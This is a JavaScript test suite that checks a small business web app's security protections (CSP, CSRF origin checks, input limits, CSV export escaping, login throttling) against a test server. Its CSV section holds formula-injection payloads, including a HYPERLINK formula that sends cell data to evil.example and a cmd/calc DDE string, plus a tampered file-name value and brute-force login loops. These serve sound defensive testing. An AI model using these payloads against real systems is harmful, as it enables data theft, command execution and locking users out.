// tests/security.mjs — checks the protections described in README, Security, against a running
// test server. Run it after tests/e2e.mjs, on the same throwaway database (it adds test expenses).
// The last checks make wrong logins until every new login on that server is paused for 15 minutes.
// If NEXTAUTH_SECRET / ADMIN_PASSWORD_HASH are set in the environment, it also proves they never leak.
// Usage: npm run test:security   (or node tests/security.mjs http://localhost:3100)
const BASE = process.argv[2] ?? process.env.TEST_BASE_URL ?? "http://localhost:3100";
const EMAIL = process.env.TEST_EMAIL ?? "tester@example.com";
const PASSWORD = process.env.TEST_PASSWORD ?? "test-pass-123";
let cookie = "";
let pass = 0, fail = 0;
function check(name, cond, extra) {
  if (cond) { pass++; console.log("PASS", name); }
  else { fail++; console.log("FAIL", name, extra !== undefined ? JSON.stringify(extra).slice(0, 500) : ""); }
}

async function login(email = EMAIL, password = PASSWORD, ip) {
  const r1 = await fetch(BASE + "/api/auth/csrf");
  const set1 = r1.headers.getSetCookie().map(c => c.split(";")[0]);
  const { csrfToken } = await r1.json();
  const r2 = await fetch(BASE + "/api/auth/callback/credentials", {
    method: "POST",
    headers: { "Content-Type": "application/x-www-form-urlencoded", Cookie: set1.join("; "), ...(ip ? { "X-Forwarded-For": ip } : {}) },
    body: new URLSearchParams({ csrfToken, email, password, json: "true" }),
    redirect: "manual",
  });
  const setCookies = r2.headers.getSetCookie();
  const session = setCookies.find(c => c.includes("session-token="));
  return { ok: !!session, session, cookie: [...set1, ...setCookies.map(c => c.split(";")[0])].join("; "), body: await r2.text() };
}

async function call(path, { method = "GET", headers = {}, body, auth = true } = {}) {
  const res = await fetch(BASE + path, { method, headers: { ...(auth ? { Cookie: cookie } : {}), ...headers }, body, redirect: "manual" });
  const text = await res.text();
  let data = null; try { data = JSON.parse(text); } catch { data = text; }
  return { status: res.status, headers: res.headers, text, data };
}
const json = (path, obj, extraHeaders = {}) =>
  call(path, { method: "POST", headers: { "Content-Type": "application/json", ...extraHeaders }, body: JSON.stringify(obj) });

const today = (() => { const d = new Date(); return `${d.getFullYear()}-${String(d.getMonth() + 1).padStart(2, "0")}-${String(d.getDate()).padStart(2, "0")}`; })();
const expense = (description, extra = {}) => ({ description, category: "Other", amount: 1, payment_type: "CASH", date: today, ...extra });

// ── Login and session ──
{
  const l = await login();
  check("login works", l.ok);
  cookie = l.cookie;
  const settings = await call("/api/settings");
  if (settings.data?.business_name !== "Test Traders") {
    console.error("\nRun tests/e2e.mjs first: this suite only runs on the test database it sets up. Nothing was changed.");
    process.exit(2);
  }
  const exp = Date.parse(l.session.match(/Expires=([^;]+)/i)?.[1] ?? "");
  const hours = (exp - Date.now()) / 3600e3;
  check("login lasts 12 hours, not 30 days", hours > 11.9 && hours < 12.1, hours);
  check("session cookie is HttpOnly and SameSite=Lax", /HttpOnly/i.test(l.session) && /SameSite=Lax/i.test(l.session), l.session.replace(/=[^;]{20,}/, "=…"));
  const bad = await login(EMAIL, "wrong-password");
  check("wrong password is refused", !bad.ok);
}

// ── Security headers on pages ──
{
  const a = await call("/dashboard");
  const b = await call("/dashboard");
  const csp = a.headers.get("content-security-policy") ?? "";
  const nonce = csp.match(/'nonce-([^']+)'/)?.[1];
  check("page has a Content Security Policy with a nonce", !!nonce && csp.includes("'strict-dynamic'"), csp);
  check("policy blocks framing, plugins, foreign forms and foreign connections",
    ["frame-ancestors 'none'", "object-src 'none'", "form-action 'self'", "connect-src 'self'", "base-uri 'self'"].every(d => csp.includes(d)), csp);
  check("policy has no unsafe-eval in production", !csp.includes("unsafe-eval"));
  const scripts = [...a.text.matchAll(/<script\b[^>]*>/g)].map(m => m[0]);
  check("every script tag on the page carries the nonce", scripts.length > 0 && scripts.every(s => s.includes(`nonce="${nonce}"`)), scripts.filter(s => !s.includes(nonce)).slice(0, 2));
  const nonce2 = (b.headers.get("content-security-policy") ?? "").match(/'nonce-([^']+)'/)?.[1];
  check("nonce is different on every request", nonce2 && nonce2 !== nonce);
  check("X-Frame-Options DENY", a.headers.get("x-frame-options") === "DENY");
  check("X-Content-Type-Options nosniff", a.headers.get("x-content-type-options") === "nosniff");
  check("Referrer-Policy same-origin", a.headers.get("referrer-policy") === "same-origin");
  check("Permissions-Policy turns off camera, microphone, location", (a.headers.get("permissions-policy") ?? "").includes("camera=()"));
  check("no X-Powered-By header", !a.headers.has("x-powered-by"));
  const login = await call("/login", { auth: false });
  check("login page also has the policy", (login.headers.get("content-security-policy") ?? "").includes("'nonce-"));
}

// ── API responses ──
{
  const d = await call("/api/dashboard");
  check("API data is not cached by the browser", /no-store/.test(d.headers.get("cache-control") ?? ""), d.headers.get("cache-control"));
  check("API sends no CORS permission", !d.headers.has("access-control-allow-origin"));
  const bc = await call("/api/barcode/ITEM-001");
  check("barcode image caching is private", bc.status === 200 && /^private/.test(bc.headers.get("cache-control") ?? ""), [bc.status, bc.headers.get("cache-control")]);
  const bad = await call("/api/barcode/%3Cscript%3E");
  check("barcode rejects text that is not a SKU", bad.status === 400, bad.status);
  const u = await call("/api/security", { auth: false });
  check("security checklist needs login", u.status === 401, u.status);
  const s = await call("/api/security");
  const byId = Object.fromEntries((Array.isArray(s.data) ? s.data : []).map(c => [c.id, c]));
  check("security checklist lists secret, password, database account and HTTPS",
    ["secret", "password", "database", "https"].every(k => byId[k] && typeof byId[k].ok === "boolean" && byId[k].detail), s.data);
  const leaked = [process.env.NEXTAUTH_SECRET, process.env.ADMIN_PASSWORD_HASH, process.env.ADMIN_PASSWORD].filter(v => v && s.text.includes(v));
  check("security checklist never shows secret values", leaked.length === 0);
}

// ── Cross-site requests (CSRF) ──
{
  const evil = await json("/api/expenses", expense("CSRF test"), { Origin: "http://evil.example" });
  check("POST from another website is blocked", evil.status === 403, evil);
  const nul = await json("/api/expenses", expense("CSRF test"), { Origin: "null" });
  check("POST from a sandboxed/file page (Origin: null) is blocked", nul.status === 403, nul.status);
  const sub = await json("/api/expenses", expense("CSRF test"), { Origin: "http://localhost:3101" });
  check("POST from another port on the same computer is blocked", sub.status === 403, sub.status);
  const own = await json("/api/expenses", expense("Same-site save"), { Origin: BASE });
  check("POST from StockPad's own pages still works", own.status === 201, own);
  const del = await call("/api/expenses?id=" + own.data?.id, { method: "DELETE", headers: { Origin: "http://evil.example" } });
  check("DELETE from another website is blocked", del.status === 403, del.status);
  const form = await call("/api/expenses", { method: "POST", headers: { "Content-Type": "application/x-www-form-urlencoded" }, body: "description=x&amount=1" });
  check("form-encoded body (what a foreign HTML form sends) is refused", form.status === 415, form.status);
  const plain = await call("/api/expenses", { method: "POST", headers: { "Content-Type": "text/plain" }, body: JSON.stringify(expense("text/plain")) });
  check("text/plain body is refused", plain.status === 415, plain.status);
  const charset = await call("/api/expenses", { method: "POST", headers: { "Content-Type": "application/json; charset=utf-8" }, body: JSON.stringify(expense("charset ok")) });
  check("application/json with charset is accepted", charset.status === 201, charset);
}

// ── Input limits ──
{
  const big = await call("/api/expenses", { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify(expense("x".repeat(300_000))) });
  check("body over 256 KB is refused (413)", big.status === 413, big.status);
  const long = await json("/api/expenses", expense("x".repeat(5001)));
  check("text over 5000 characters is refused", long.status === 400 && /too long/i.test(long.data?.error ?? ""), long.data);
  const huge = await json("/api/expenses", expense("Huge", { amount: 1e12 }));
  check("absurd amount is refused before reaching the database", huge.status === 400 && /too large/i.test(huge.data?.error ?? ""), huge.data);
  const rows = await json("/api/orders", { customer: { name: "x" }, lines: Array.from({ length: 501 }, () => ({ itemId: "x", quantity: 1, unit_price: 1 })) });
  check("more than 500 rows is refused", rows.status === 400 && /too many/i.test(rows.data?.error ?? ""), rows.data);
  let deep = {}; for (let i = 0; i < 20; i++) deep = { a: deep };
  const nest = await json("/api/expenses", deep);
  check("deeply nested data is refused", nest.status === 400, nest.status);
  const broken = await call("/api/expenses", { method: "POST", headers: { "Content-Type": "application/json" }, body: "{not json" });
  check("broken JSON gives a clear 400, not a crash", broken.status === 400 && broken.data?.error === "Invalid data", broken);
}

// ── CSV exports cannot carry Excel formulas ──
{
  await json("/api/expenses", expense('=HYPERLINK("http://evil.example/?d="&A1,"Click")', { remark: "+91 98200 12345" }));
  await json("/api/expenses", expense("@SUM(1+1)*cmd|' /C calc'!A0"));
  await json("/api/expenses", expense("-2+3", { remark: "-500" }));
  const csv = await call(`/api/export/expenses?from=${today}&to=${today}`);
  const lines = csv.text.split("\r\n");
  const row = s => lines.find(l => l.includes(s)) ?? "";
  check("formula text is exported as plain text (leading ')", row("HYPERLINK").includes(`"'=HYPERLINK(`), row("HYPERLINK"));
  check("@ formula is neutralised", row("@SUM").includes("'@SUM"), row("@SUM"));
  check("- formula is neutralised", row("-2+3").includes("'-2+3"), row("-2+3"));
  check("phone numbers and plain numbers are left as they are", row("HYPERLINK").includes(",+91 98200 12345") && row("-2+3").includes(",-500"), [row("HYPERLINK"), row("-2+3")]);
  const name = await call(`/api/export/expenses?from=${encodeURIComponent('2026-01-01"; evil=1')}`);
  check("download file name ignores tampered dates", name.headers.get("content-disposition") === 'attachment; filename="stockpad-expenses-all.csv"', name.headers.get("content-disposition"));
}

// ── Invoice page ──
{
  const orders = await call("/api/orders");
  const id = (Array.isArray(orders.data) ? orders.data : orders.data?.orders ?? [])[0]?.id;
  const inv = await call(`/api/orders/${id}/invoice`);
  const csp = inv.headers.get("content-security-policy") ?? "";
  const nonce = csp.match(/'nonce-([^']+)'/)?.[1];
  check("invoice has its own strict policy (default-src 'none')", inv.status === 200 && csp.startsWith("default-src 'none'") && !!nonce, [inv.status, csp]);
  check("invoice script carries the nonce and no inline onclick handlers remain", inv.text.includes(`<script nonce="${nonce}">`) && !/\son\w+=/.test(inv.text));
  check("invoice is not cached", /no-store/.test(inv.headers.get("cache-control") ?? ""), inv.headers.get("cache-control"));
}

// ── Brute force (last: it pauses logins for 15 minutes on this server) ──
{
  const paused = r => !r.ok && /Too many wrong attempts/.test(decodeURIComponent(r.body).replace(/\+/g, " "));
  // A second login to prove the total limit pauses everyone, not just the name being guessed.
  const made = await json("/api/users", { name: "Limit Check", username: "limit.check", role: "STAFF", password: "Counter#2026" });
  check("a staff login for the limit check is created", made.status === 201 || made.status === 409, made.status);

  for (let i = 0; i < 10; i++) await login(EMAIL, "guess-" + i, `203.0.113.${i + 1}`);
  const after = await login(EMAIL, PASSWORD, "198.51.100.7");
  check("after 5 wrong passwords for one login, even the right password is paused, from any address", paused(after), decodeURIComponent(after.body).slice(0, 200));
  const other = await login("limit.check", "Counter#2026", "198.51.100.8");
  check("other logins still work while one login is paused", other.ok, decodeURIComponent(other.body).slice(0, 200));

  // 30 wrong passwords in 15 minutes, whatever the names and addresses, pause every new login.
  let all = false;
  for (let i = 0; i < 40 && !all; i++) all = paused(await login(`nobody${i}`, "guess", `198.18.${i}.1`));
  const blocked = await login("limit.check", "Counter#2026", "198.51.100.9");
  check("after 30 wrong passwords in total, every new login is paused", all && paused(blocked), decodeURIComponent(blocked.body).slice(0, 200));
  const still = await call("/api/dashboard");
  check("devices already logged in keep working during the pause", still.status === 200, still.status);
}

console.log(`\n${pass} passed, ${fail} failed`);
process.exit(fail ? 1 : 0);
